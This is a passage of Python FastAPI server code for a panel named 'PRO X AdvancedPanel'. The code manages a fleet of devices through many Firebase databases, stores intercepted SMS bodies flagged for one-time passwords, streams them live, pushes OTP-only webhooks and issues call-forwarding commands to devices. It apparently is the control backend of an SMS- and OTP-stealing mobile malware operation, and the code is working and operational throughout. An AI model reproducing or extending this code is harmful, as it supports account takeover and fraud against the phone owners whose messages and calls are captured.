                r = await c.get(f"https://api.telegram.org/bot{tg_token}/getMe")
            report["components"]["telegram"] = {
                "ok": r.status_code == 200,
                "latency_ms": round((time.monotonic() - t0) * 1000, 1)
            }
        except Exception as e:
            report["components"]["telegram"] = {"ok": False, "error": type(e).__name__}
    else:
        report["components"]["telegram"] = {"ok": False, "error": "no token configured"}

    # Worker
    report["components"]["firebase_worker"] = {
        "ok": bool(_worker_is_leader),
        "is_leader": bool(_worker_is_leader),
        "task_alive": bool(_firebase_worker_task and not _firebase_worker_task.done()),
    }

    return report


# ─── Ensure performance indexes exist on startup ──────────────────────────────
try:
    with db_conn() as _idx_conn:
        for _in, _tb, _cl in [
            ("idx_cc_svc_num", "check_cache", "service, number"),
            ("idx_cc_checked", "check_cache", "checked_at DESC"),
            ("idx_sef_at",     "sms_event_feed", "at DESC"),
            ("idx_cfl_device", "call_forward_log", "device_key, issued_at DESC"),
            ("idx_sbs_otp",    "sms_body_store", "has_otp, stored_at DESC"),
            ("idx_audit_at",   "audit_log", "at DESC"),
        ]:
            try:
                _idx_conn.execute(f"CREATE INDEX IF NOT EXISTS {_in} ON {_tb}({_cl})")
            except Exception:
                pass
    log.info("v3_final.performance_indexes ok")
except Exception as _idx_e:
    log.warning("v3_final.indexes_deferred err=%s", _idx_e)


# ─── Global Blocked Providers V3 ──────────────────────────────────────────────

class BlockProviderRequest(BaseModel):
    sender: str = Field(min_length=1, max_length=180)


@app.get("/api/v3/providers/blocked", dependencies=[Depends(require_dashboard_auth)])
async def v3_list_blocked_providers():
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT sender_key, display_name, blocked_at FROM blocked_providers ORDER BY blocked_at DESC"
        ).fetchall()
    return {
        "blocked": [{"sender_key": r[0], "sender": r[1], "blocked_at": r[2]} for r in rows],
        "total": len(rows),
    }


@app.post("/api/v3/providers/blocked", dependencies=[Depends(require_dashboard_auth)])
async def v3_block_provider(req: BlockProviderRequest):
    display = req.sender.strip()
    key = display.casefold()
    if not key:
        raise HTTPException(400, "Provider name required")
    now = _now_iso()
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO blocked_providers(sender_key, display_name, blocked_at) VALUES(?,?,?) "
            "ON CONFLICT(sender_key) DO UPDATE SET display_name=excluded.display_name, blocked_at=excluded.blocked_at",
            (key, display, now),
        )
    _FLEET_CACHE["data"] = None
    audit_event("provider.block", f"sender={display}")
    return {"ok": True, "sender": display, "sender_key": key, "blocked_at": now}


@app.delete("/api/v3/providers/blocked/{sender}", dependencies=[Depends(require_dashboard_auth)])
async def v3_unblock_provider(sender: str):
    key = sender.strip().casefold()
    with db_conn() as conn:
        cur = conn.execute("DELETE FROM blocked_providers WHERE sender_key=?", (key,))
    _FLEET_CACHE["data"] = None
    audit_event("provider.unblock", f"sender={sender}")
    return {"ok": True, "removed": cur.rowcount > 0, "sender_key": key}


# ─── Favorite Accounts V3 ─────────────────────────────────────────────────────

class FavoriteAccountToggleRequest(BaseModel):
    url: str = Field(min_length=4, max_length=300)


@app.get("/api/v3/accounts/favorites", dependencies=[Depends(require_dashboard_auth)])
async def v3_list_favorite_accounts():
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT url_key, url, updated_at FROM favorite_accounts ORDER BY updated_at DESC"
        ).fetchall()
    return {"favorites": [{"url_key": r[0], "url": r[1], "updated_at": r[2]} for r in rows]}


@app.post("/api/v3/accounts/favorites/toggle", dependencies=[Depends(require_dashboard_auth)])
async def v3_toggle_favorite_account(req: FavoriteAccountToggleRequest):
    clean = req.url.strip().rstrip("/")
    key = clean.lower()
    now = _now_iso()
    with db_conn() as conn:
        existing = conn.execute("SELECT 1 FROM favorite_accounts WHERE url_key=?", (key,)).fetchone()
        if existing:
            conn.execute("DELETE FROM favorite_accounts WHERE url_key=?", (key,))
            fav = False
        else:
            conn.execute(
                "INSERT INTO favorite_accounts(url_key, url, updated_at) VALUES(?,?,?)",
                (key, clean, now),
            )
            fav = True
    return {"ok": True, "url": clean, "url_key": key, "favorite": fav}


# ─── Backend 0ms Delta & Live Stream V3 ───────────────────────────────────────

@app.get("/api/v3/fleet/delta", dependencies=[Depends(require_dashboard_auth)])
async def v3_fleet_delta(since: int = 0, limit: int = 50, refresh: bool = False):
    t0 = time.monotonic()
    # Trigger non-blocking background refresh if stale (>3s) or explicitly requested
    if refresh or (time.monotonic() - _DELTA_STATE["last_poll_ts"]) > 3.0:
        try:
            asyncio.create_task(_warm_delta_bg())
        except Exception:
            pass
    # On very first cold call with empty delta, do one quick warm if accounts exist
    if _DELTA_STATE["seq"] == 0 and since == 0 and _get_all_fb_accounts():
        try:
            snap = await _fetch_fleet_snapshot(per_device_limit=50)
            _ingest_snapshot_to_delta(snap)
        except Exception:
            pass
    blocked_set = _get_blocked_providers()
    max_msg = max(1, min(int(limit or 50), 50))
    devs = [d for (s, d) in _DELTA_STATE["devices"].values() if s > since]
    msgs = [
        m for (s, m) in sorted(_DELTA_STATE["messages"].values(), key=lambda x: x[0], reverse=True)
        if s > since and not _is_provider_blocked(m.get("sender", ""), blocked_set)
    ][:max_msg]
    return {
        "ok": True,
        "seq": _DELTA_STATE["seq"],
        "full": since == 0,
        "devices": devs,
        "messages": msgs,
        "server_ms": round((time.monotonic() - t0) * 1000, 2),
    }


@app.get("/api/v3/fleet/stream", dependencies=[Depends(require_dashboard_auth)])
async def v3_fleet_stream():
    if len(_DELTA_STATE["subscribers"]) >= 500:
        raise HTTPException(503, "Too many concurrent live stream subscribers")
    q: asyncio.Queue = asyncio.Queue(maxsize=64)
    _DELTA_STATE["subscribers"].add(q)

    async def _gen():
        try:
            yield f"event: connected\ndata: {json.dumps({'seq': _DELTA_STATE['seq']})}\n\n"
            while True:
                try:
                    item = await asyncio.wait_for(q.get(), timeout=15.0)
                    blocked_set = _get_blocked_providers()
                    msgs = [m for m in item.get("messages", []) if not _is_provider_blocked(m.get("sender", ""), blocked_set)]
                    out = {"seq": item["seq"], "devices": item.get("devices", []), "messages": msgs}
                    if out["devices"] or out["messages"]:
                        yield f"event: delta\ndata: {json.dumps(out)}\n\n"
                except asyncio.TimeoutError:
                    yield f": keepalive {_DELTA_STATE['seq']}\n\n"
        finally:
            _DELTA_STATE["subscribers"].discard(q)

    return StreamingResponse(_gen(), media_type="text/event-stream", headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


@app.get("/api/v3/performance", dependencies=[Depends(require_dashboard_auth)])
async def v3_performance_telemetry():
    now_mono = time.monotonic()
    open_cb = [h for h, st in _HOST_CIRCUIT_BREAKER.items() if now_mono < st.get("until", 0.0)]
    fav_cnt = 0
    blk_cnt = 0
    try:
        with db_conn() as conn:
            fav_cnt = conn.execute("SELECT COUNT(*) FROM favorite_accounts").fetchone()[0]
            blk_cnt = conn.execute("SELECT COUNT(*) FROM blocked_providers").fetchone()[0]
    except Exception:
        pass
    return {
        "ok": True,
        "delta_seq": _DELTA_STATE["seq"],
        "cached_devices": len(_DELTA_STATE["devices"]),
        "cached_messages": len(_DELTA_STATE["messages"]),
        "active_sse_clients": len(_DELTA_STATE["subscribers"]),
        "circuit_breaker_open_hosts": open_cb,
        "blocked_providers_count": blk_cnt,
        "favorite_accounts_count": fav_cnt,
        "http_pool_active": _SHARED_HTTP_CLIENT is not None and not _SHARED_HTTP_CLIENT.is_closed,
        "uptime_seconds": round(now_mono - APP_STARTED_AT, 1),
    }


# ─── PWA Manifest, Webhooks, Pruner, Retention & Forward Templates ──────────

@app.get("/manifest.json")
async def pwa_manifest():
    p = Path(FRONTEND_DIR) / "manifest.json"
    if p.is_file():
        return FileResponse(str(p), media_type="application/manifest+json")
    return {"name": "PRO X AdvancedPanel", "short_name": "PRO X", "start_url": "/", "display": "standalone"}


class WebhookCreateRequest(BaseModel):
    name: str = Field(min_length=1, max_length=60)
    url: str = Field(min_length=8, max_length=400)
    otp_only: bool = False


@app.get("/api/v3/webhooks", dependencies=[Depends(require_dashboard_auth)])
async def v3_list_webhooks():
    with db_conn() as conn:
        rows = conn.execute("SELECT id, name, url, otp_only, enabled, created_at FROM webhooks ORDER BY id DESC").fetchall()
    return {"webhooks": [{"id": r[0], "name": r[1], "url": r[2], "otp_only": bool(r[3]), "enabled": bool(r[4]), "created_at": r[5]} for r in rows]}


@app.post("/api/v3/webhooks", dependencies=[Depends(require_dashboard_auth)])
async def v3_add_webhook(req: WebhookCreateRequest):
    u = req.url.strip()
    if not u.startswith(("https://", "http://")):
        raise HTTPException(400, "Webhook URL must start with http:// or https://")
    now = _now_iso()
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO webhooks(name, url, otp_only, enabled, created_at) VALUES(?,?,?,1,?) "
            "ON CONFLICT(url) DO UPDATE SET name=excluded.name, otp_only=excluded.otp_only, enabled=1",
            (req.name.strip(), u, int(req.otp_only), now),
        )
    audit_event("webhook.add", f"name={req.name}")
    return {"ok": True, "name": req.name.strip(), "url": u}


@app.delete("/api/v3/webhooks/{wh_id}", dependencies=[Depends(require_dashboard_auth)])
async def v3_delete_webhook(wh_id: int):
    with db_conn() as conn:
        cur = conn.execute("DELETE FROM webhooks WHERE id=?", (wh_id,))
    return {"ok": True, "deleted": cur.rowcount > 0}


@app.post("/api/v3/firebase/prune-scan", dependencies=[Depends(require_dashboard_auth)])
async def v3_firebase_prune_scan(delete_dead: bool = False):
    accounts = _get_all_fb_accounts()
    client = _get_http_client()
    sem = asyncio.Semaphore(32)
    healthy, dead = [], []

    async def _probe(host, db_url, enc_auth):
        auth = _decrypt_auth(enc_auth)
        async with sem:
            try:
                r = await asyncio.wait_for(
                    client.get(f"{db_url.rstrip('/')}/clients.json", params={"auth": auth, "shallow": "true"} if auth else {"shallow": "true"}),
                    timeout=3.5,
                )
                if r.status_code in (200, 404):
                    healthy.append({"host": host, "status": r.status_code})
                else:
                    dead.append({"host": host, "reason": f"HTTP {r.status_code}"})
            except Exception as exc:
                dead.append({"host": host, "reason": type(exc).__name__})

    await asyncio.gather(*[_probe(h, u, a) for h, u, a in accounts])
    removed = 0
    if delete_dead and dead:
        with db_conn() as conn:
            for item in dead:
                cur = conn.execute("DELETE FROM firebase_accounts WHERE host=?", (item["host"],))
                removed += cur.rowcount
        _FLEET_CACHE["data"] = None
        _save_accounts_backup_file()
        audit_event("firebase.prune", f"removed={removed}")
    return {"ok": True, "total": len(accounts), "healthy_count": len(healthy), "dead_count": len(dead), "dead": dead[:100], "removed": removed}


@app.post("/api/v3/maintenance/purge", dependencies=[Depends(require_dashboard_auth)])
async def v3_maintenance_purge(days: int = 30):
    days = max(1, min(int(days or 30), 365))
    cutoff = (datetime.now(timezone.utc) - timedelta(days=days)).isoformat()
    with db_conn() as conn:
        c1 = conn.execute("DELETE FROM sms_body_store WHERE stored_at < ?", (cutoff,)).rowcount
        c2 = conn.execute("DELETE FROM sms_event_feed WHERE at < ?", (cutoff,)).rowcount
        c3 = conn.execute("DELETE FROM audit_log WHERE at < ?", (cutoff,)).rowcount
    audit_event("maintenance.purge", f"days={days} sms={c1} feed={c2} audit={c3}")
    return {"ok": True, "days": days, "purged": {"sms_body_store": c1, "sms_event_feed": c2, "audit_log": c3}}


class ForwardTemplateRequest(BaseModel):
    name: str = Field(min_length=1, max_length=40)
    number: str = Field(min_length=10, max_length=20)
    sim: int = Field(default=1, ge=1, le=2)


@app.get("/api/v3/call-forward/templates", dependencies=[Depends(require_dashboard_auth)])
async def v3_list_forward_templates():
    with db_conn() as conn:
        rows = conn.execute("SELECT name, number, sim, updated_at FROM forward_templates ORDER BY updated_at DESC").fetchall()
    return {"templates": [{"name": r[0], "number": r[1], "sim": r[2], "updated_at": r[3]} for r in rows]}


@app.post("/api/v3/call-forward/templates", dependencies=[Depends(require_dashboard_auth)])
async def v3_save_forward_template(req: ForwardTemplateRequest):
    digits = re.sub(r"\D", "", req.number)[-10:]
    if len(digits) < 10:
        raise HTTPException(422, "Enter a valid 10-digit number")
    now = _now_iso()
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO forward_templates(name, number, sim, updated_at) VALUES(?,?,?,?) "
            "ON CONFLICT(name) DO UPDATE SET number=excluded.number, sim=excluded.sim, updated_at=excluded.updated_at",
            (req.name.strip(), digits, req.sim, now),
        )
    return {"ok": True, "name": req.name.strip(), "number": digits, "sim": req.sim}


@app.delete("/api/v3/call-forward/templates/{name}", dependencies=[Depends(require_dashboard_auth)])
async def v3_delete_forward_template(name: str):
    with db_conn() as conn:
        cur = conn.execute("DELETE FROM forward_templates WHERE name=?", (name.strip(),))
    return {"ok": True, "deleted": cur.rowcount > 0}


# ─── SPA Catch-All Routes (must be registered last, after all /api/v2 and /api/v3 routes) ───

@app.get("/{account_slot}")
async def spa_account_root(account_slot: str):
    if account_slot in ("api", "frontend", "api-check", "docs", "openapi.json", "redoc"):
        raise HTTPException(404)
    if account_slot in _SAFE_FLAT_ASSETS:
        # PURE-HTML REWRITE: flat assets now live under frontend/ root or
        # frontend/assets/css; also check frontend/ root.
        for _candidate in (Path(FRONTEND_DIR) / account_slot,
                           Path(FRONTEND_DIR) / "assets" / "css" / account_slot):
            if _candidate.is_file():
                return FileResponse(str(_candidate))
    # Pure-HTML rewrite: no SPA fallback any more — everything is /.
    return RedirectResponse(url="/", status_code=302)

@app.get("/{account_slot}/{sub_route:path}")
async def spa_account_subroute(account_slot: str, sub_route: str):
    if account_slot in ("api", "frontend"):
        raise HTTPException(404)
    return RedirectResponse(url="/", status_code=302)
